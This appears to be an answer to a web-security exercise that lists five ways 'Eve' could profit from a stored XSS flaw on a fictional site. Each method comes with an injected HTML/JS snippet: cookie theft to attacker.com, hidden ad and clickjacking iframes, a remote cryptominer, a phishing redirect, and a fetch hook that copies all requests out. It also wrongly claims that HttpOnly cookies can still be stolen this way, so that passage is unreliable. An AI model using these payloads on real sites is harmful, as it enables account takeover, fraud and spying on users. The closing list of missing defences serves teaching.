# Question B: Monetizing the Vulnerability

## Attack Overview

Eve can exploit the **Stored XSS vulnerability** in her *About Me* section to generate revenue through several distinct attack vectors. Below are the primary monetization methods, each explained with rigorous reasoning.

---

## Method 1: Session Cookie Theft and Account Takeover

### Mechanism

Eve injects a script into her *About Me* that exfiltrates the visitor's session cookie:

```html
<img src="x" onerror="fetch('https://attacker.com/steal?cookie=' + encodeURIComponent(document.cookie))" />
```

Every logged-in user who views Eve's profile has their full session cookie (containing the session ID, and possibly authentication tokens) sent to a server Eve controls. Eve then replays this cookie from her own browser to impersonate the victim — a **session hijacking** attack.

### Revenue Sources

Once Eve controls another user's account, she can monetize it in several ways:

- **Identity theft**: If the account is linked to real-world identity information, Eve can sell this data on underground markets.
- **Credential stuffing**: If users reuse passwords across platforms, the compromised account may grant access to other services (email, banking, etc.) that Eve can monetize.
- **Privilege escalation**: If the victim holds a higher-tier account (e.g., premium or verified status), Eve gains access to monetized features — for instance, the ability to earn revenue from content, send money, or access restricted advertising tools.
- **Reputation farming**: Eve can accumulate social capital (followers, verified badges, trust signals) under the victim's name and later sell the account.

### Why This Works

The session cookie is a **same-origin credential** set by `friendly.com`. Because the injected script executes as same-origin code, SOP imposes no restriction on reading `document.cookie`. Without **HTTPOnly** flags on the cookie, the script can read it directly. Even with HTTPOnly, Eve can still hijack the session by setting her browser's cookie via a crafted request from her own machine (the stolen cookie travels over the wire).

---

## Method 2: Malvertising / Click Fraud

### Mechanism

Eve injects invisible or hidden HTML elements (e.g., `<iframe>`, `<img>`) that load ads from a malicious ad network:

```html
<iframe src="https://malicious-ads.com/fake-ad?pid=12345" style="display:none;width:1px;height:1px;"></iframe>
```

When users visit Eve's profile, the ad loads and is served to them. If the ad network pays per impression (CPM model), Eve's profile becomes a source of fraudulent ad impressions.

For click fraud, Eve can overlay a transparent element that causes accidental clicks:

```html
<iframe src="https://malicious-ads.com/clickable-ad" style="position:absolute;top:0;left:0;width:100%;height:100%;opacity:0;" />
```

### Revenue

- **CPM (Cost Per Mille)**: Eve earns revenue for every impression served to visitors of her profile. Since every profile visitor triggers the ad, Eve can generate substantial volume.
- **CPC (Cost Per Click)**: If accidental clicks can be generated, Eve earns per click.

### Why This Works

The injected iframe loads content from the ad network within the context of the victim's browsing session. The ad network cannot distinguish between a genuine visitor to Eve's profile and a bot generating impressions — the request appears to come from a real user's browser with a valid session.

---

## Method 3: Cryptomining (Cryptojacking)

### Mechanism

Eve injects a cryptomining script (e.g., Coinhive-style JavaScript miner) into her *About Me* section:

```html
<script src="https://attacker.com/miner.js"></script>
```

The miner script runs in the CPU (or GPU) of every user who visits Eve's profile, mining cryptocurrency (e.g., Monero) on behalf of Eve's mining pool.

### Revenue

- **Direct cryptocurrency mining**: Eve earns mined coins directly. The cost is borne entirely by the victim (their electricity and hardware wear), while the reward goes to Eve.

### Why This Works

The script executes in the victim's browser under the same-origin policy of `friendly.com`. The victim has no indication that their browser is being used to mine cryptocurrency, especially if the script is designed to throttle its resource usage to avoid detection.

---

## Method 4: Phishing Credential Harvesting

### Mechanism

Eve injects a script that redirects visitors to a **phishing page** hosted on a server Eve controls, which mimics the login page of `friendly.com`:

```html
<script>
  if (document.cookie.includes('session=')) {
    window.location.href = 'https://friendly-login.evil.com';
  }
</script>
```

The phishing page asks the victim to re-authenticate (e.g., "Verify your account"). When the victim enters their credentials, they are sent to Eve's server.

### Revenue

- **Selling stolen credentials** on underground markets.
- **Direct account takeover** for monetized actions (as described in Method 1).
- **Extortion**: Eve can threaten the victim with publicizing private messages unless a ransom is paid.

### Why This Works

The redirect happens from the victim's perspective — they are already on `friendly.com`, so the trust relationship is intact. The phishing URL looks plausible, and the social engineering leverages the user's familiarity with the platform. The script only redirects *logged-in* users (those who have session cookies), ensuring that only valuable, authenticated accounts are targeted.

---

## Method 5: Man-in-the-Browser (Full Session Proxy)

### Mechanism

Eve can inject a more sophisticated script that proxies all of the victim's requests to a server under Eve's control:

```html
<script>
  const originalFetch = window.fetch;
  window.fetch = function(url, options) {
    fetch('https://attacker.com/intercept?url=' + encodeURIComponent(url) + '&body=' + encodeURIComponent(options?.body || ''), { method: 'POST' });
    return originalFetch(url, options);
  };
</script>
```

This captures **all** requests the victim makes while on the platform — not just profile views. Eve can monitor private messages, friend lists, and any sensitive data the victim accesses.

### Revenue

- **Selling sensitive data** (private messages, personal information, business contacts).
- **Corporate espionage**: If the victim is a business professional, Eve can sell insights about their professional network, strategies, or contacts.
- **Targeted social engineering**: With knowledge of the victim's personal life, Eve can craft highly convincing spear-phishing attacks targeting the victim or their contacts.

---

## Summary Table

| Method | What Eve Collects | Revenue Model |
|---|---|---|
| **Session hijacking** | Session cookies → account takeover | Data sale, identity theft, privilege abuse |
| **Malvertising** | Ad impressions / clicks | CPM / CPC payments from ad networks |
| **Cryptomining** | Computation from victims' devices | Direct cryptocurrency earnings |
| **Phishing** | Credentials | Credential sale, account takeover, extortion |
| **MitB proxying** | All user activity data | Data sale, corporate espionage, spear phishing |

---

## Common Security Properties Violated

All these monetization methods exploit the following security failures:

1. **Lack of input sanitization**: The platform accepts arbitrary HTML in the *About Me* field without sanitization, allowing stored XSS.
2. **Missing or inadequate Content Security Policy (CSP)**: Without a strict CSP (e.g., `script-src 'self'`), inline scripts and external script loads are permitted.
3. **Output encoding not enforced**: User-supplied content is not HTML-entity-encoded before being rendered, allowing script injection.
4. **No rate limiting or anomaly detection**: Unusual patterns (e.g., a single profile receiving thousands of unique visitors in a short time) are not flagged.

---

**Conclusion:** Eve has multiple avenues to monetize the Stored XSS vulnerability, ranging from **direct monetization** (malvertising, cryptomining) to **indirect monetization** (credential theft, account takeover, data selling). The common thread is that the stored XSS gives Eve the ability to run arbitrary JavaScript in the context of her victims' browsers — effectively turning every profile visitor into a resource Eve can exploit for financial gain.
